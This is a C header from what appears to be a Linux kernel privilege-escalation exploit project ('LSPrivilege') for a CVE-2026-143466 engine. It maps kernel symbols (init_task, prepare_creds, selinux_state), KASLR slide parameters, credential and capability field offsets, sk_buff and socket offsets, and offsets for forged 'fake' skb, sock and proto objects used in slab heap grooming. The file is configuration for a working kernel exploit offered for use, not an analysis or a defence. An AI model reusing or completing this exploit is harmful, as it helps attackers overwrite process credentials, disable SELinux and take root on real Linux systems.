#ifndef LSPRIVILEGE_UAR143466_ENGINE_PARAMS_H
#define LSPRIVILEGE_UAR143466_ENGINE_PARAMS_H

/* Runtime profile accessors for the ported CVE-2026-143466 engine. The values
 * come from route.cve_2026_143466 in the LSPrivilege PRIV1 profile. */
#include "session/backend/cve_2026_143466/engine_state.h"

#define KP_SOCK_RFREE_JT               (lspriv_uar143466_cfg()->sock_rfree_jt)
#define KP_SOCK_WFREE_JT               (lspriv_uar143466_cfg()->sock_wfree_jt)
#define KP_SELINUX_STATE               (lspriv_uar143466_cfg()->selinux_state)
#define KP_INIT_TASK                   (lspriv_uar143466_cfg()->init_task)
#define KP_PREPARE_CREDS               (lspriv_uar143466_cfg()->prepare_creds)
#define KP_PREPARE_CREDS_CALLSITE_OFF  (lspriv_uar143466_cfg()->prepare_creds_callsite_off)
#define KP_KASLR_ALIGN                 (lspriv_uar143466_cfg()->kaslr_align)
#define KP_KASLR_MAX_SLIDE             (lspriv_uar143466_cfg()->kaslr_max_slide)
#define KP_DIRECT_MAP_BASE             (lspriv_uar143466_cfg()->direct_map_base)
#define KP_PAGE_OFFSET                 (lspriv_uar143466_cfg()->page_offset)
#define KP_BASE_MASK                   (lspriv_uar143466_cfg()->base_mask)
#define KP_MEMSTART_ALIGN              (lspriv_uar143466_cfg()->memstart_align)
#define KP_EVENT_INET_SOCK_SET_STATE   ((uint32_t)lspriv_uar143466_cfg()->event_inet_sock_set_state)
#define KP_EVENT_KMEM_CACHE_ALLOC      ((uint32_t)lspriv_uar143466_cfg()->event_kmem_cache_alloc)
#define KP_EVENT_MM_PAGE_ALLOC         ((uint32_t)lspriv_uar143466_cfg()->event_mm_page_alloc)
#define KP_UDS_ORDER                   ((uint32_t)lspriv_uar143466_cfg()->uds_order)
#define KP_UDS_GFP                     ((uint32_t)lspriv_uar143466_cfg()->uds_gfp)
#define KP_UDS_HEADER_LEN              (lspriv_uar143466_cfg()->uds_header_len)
#define KP_TCPV6_REQ_BYTES             (lspriv_uar143466_cfg()->tcpv6_req_bytes)
#define KP_OFF_TASK_TASKS              ((uint32_t)lspriv_uar143466_cfg()->task_tasks)
#define KP_OFF_TASK_TASKS_PREV         ((uint32_t)lspriv_uar143466_cfg()->task_tasks_prev)
#define KP_OFF_TASK_CRED               ((uint32_t)lspriv_uar143466_cfg()->task_cred)
#define KP_OFF_CRED_UID                ((uint32_t)lspriv_uar143466_cfg()->cred_uid)
#define KP_OFF_CRED_GID                ((uint32_t)lspriv_uar143466_cfg()->cred_gid)
#define KP_OFF_CRED_EUID               ((uint32_t)lspriv_uar143466_cfg()->cred_euid)
#define KP_OFF_CRED_EGID               ((uint32_t)lspriv_uar143466_cfg()->cred_egid)
#define KP_OFF_CRED_FSUID              ((uint32_t)lspriv_uar143466_cfg()->cred_fsuid)
#define KP_OFF_CRED_FSGID              ((uint32_t)lspriv_uar143466_cfg()->cred_fsgid)
#define KP_OFF_CRED_CAP_PRM            ((uint32_t)lspriv_uar143466_cfg()->cred_cap_prm)
#define KP_OFF_CRED_CAP_EFF            ((uint32_t)lspriv_uar143466_cfg()->cred_cap_eff)
#define KP_OFF_SOCK_RMEM_ALLOC         ((uint32_t)lspriv_uar143466_cfg()->sock_rmem_alloc)
#define KP_OFF_SOCK_SK_PROT            ((uint32_t)lspriv_uar143466_cfg()->sock_sk_prot)
#define KP_OFF_SOCK_SK_FORWARD_ALLOC   ((uint32_t)lspriv_uar143466_cfg()->sock_sk_forward_alloc)
#define KP_OFF_SOCK_SK_WMEM_ALLOC      ((uint32_t)lspriv_uar143466_cfg()->sock_sk_wmem_alloc)
#define KP_OFF_PROTO_MEMORY_ALLOCATED  ((uint32_t)lspriv_uar143466_cfg()->proto_memory_allocated)
#define KP_OFF_SKB_SK                  ((uint32_t)lspriv_uar143466_cfg()->skb_sk)
#define KP_OFF_SKB_DESTRUCTOR          ((uint32_t)lspriv_uar143466_cfg()->skb_destructor)
#define KP_OFF_SKB_TRUESIZE            ((uint32_t)lspriv_uar143466_cfg()->skb_truesize)
#define KP_OFF_SKB_USERS               ((uint32_t)lspriv_uar143466_cfg()->skb_users)
#define KP_OFF_SKB_HEAD                ((uint32_t)lspriv_uar143466_cfg()->skb_head)
#define KP_OFF_SKB_END                 ((uint32_t)lspriv_uar143466_cfg()->skb_end)
#define KP_OFF_SKB_CLONED              ((uint32_t)lspriv_uar143466_cfg()->skb_cloned)
#define KP_OFF_SKB_ACTIVE_EXTENSIONS   ((uint32_t)lspriv_uar143466_cfg()->skb_active_extensions)
#define KP_OFF_SKB_FCLONE_REF          ((uint32_t)lspriv_uar143466_cfg()->skb_fclone_ref)
#define KP_OFF_SKB_SHINFO_DATAREF      ((uint32_t)lspriv_uar143466_cfg()->skb_shinfo_dataref)
#define KP_OFF_IPV6_PINFO_ACL          ((uint32_t)lspriv_uar143466_cfg()->ipv6_pinfo_acl)
#define KP_OFF_IPV6_PINFO_OPT          ((uint32_t)lspriv_uar143466_cfg()->ipv6_pinfo_opt)
#define KP_OFF_IPV6_PINFO_PKTOPTIONS   ((uint32_t)lspriv_uar143466_cfg()->ipv6_pinfo_pktoptions)
#define KP_OFF_IPV6_PINFO_RXPMTU       ((uint32_t)lspriv_uar143466_cfg()->ipv6_pinfo_rxpmtu)
#define KP_TCPV6_OBJECT_BYTES          (lspriv_uar143466_cfg()->tcpv6_object_bytes)
#define KP_TCPV6_OBJECTS_PER_SLAB      (lspriv_uar143466_cfg()->tcpv6_objects_per_slab)
#define KP_OFF_TCP6_PINFO              ((uint32_t)lspriv_uar143466_cfg()->off_tcp6_pinfo)
#define KP_OFF_FAKE_SKB                (lspriv_uar143466_cfg()->fake_skb)
#define KP_OFF_FAKE_SHINFO             (lspriv_uar143466_cfg()->fake_shinfo)
#define KP_OFF_FAKE_SOCK               (lspriv_uar143466_cfg()->fake_sock)
#define KP_OFF_FAKE_PROTO              (lspriv_uar143466_cfg()->fake_proto)
#define KP_OFF_FAKE_DUMMY              (lspriv_uar143466_cfg()->fake_dummy)

/* Legacy oops/anchor path is intentionally not part of the LSPrivilege port. */
#define KP_SKB_BAD_HEAD                0xdead000000000000ULL
#define KP_CTL_ENTRY                   0x1ULL
#define KP_CTL_DATA                    0x2ULL
#define KP_OFF_CTL_DATA                1U
#define KP_OFF_CTL_DATA_HI             2U
#define KP_ANCHOR_M_NEXT_CJT           0x1ULL
#define KP_ANCHOR_CS_START_CJT         0x2ULL
#define KP_ANCHOR_BIT_WAIT_E80         0x3ULL
#define KP_ANCHOR_SHOW_MAP_CJT         0x4ULL
#define KP_ANCHOR_SHOW_SMAP_CJT        0x5ULL
#define KP_ANCHOR_SELINUX_SK_FREE_CJT  0x6ULL
#define KP_ANCHOR_MOUNT_LOCK           0x7ULL
#define KP_ANCHOR_RENAME_LOCK4         0x8ULL

#define NT UAR466_NT
#define NCH UAR466_NCH
#define UDS_PAIRS UAR466_UDS_PAIRS
#define NWORK UAR466_NWORK
#define PAGE UAR466_PAGE_SIZE
#define ORACLE_CAP UAR466_ORACLE_CAP
#define CALIB_TCP6 UAR466_CALIB_TCP6

#endif /* LSPRIVILEGE_UAR143466_ENGINE_PARAMS_H */
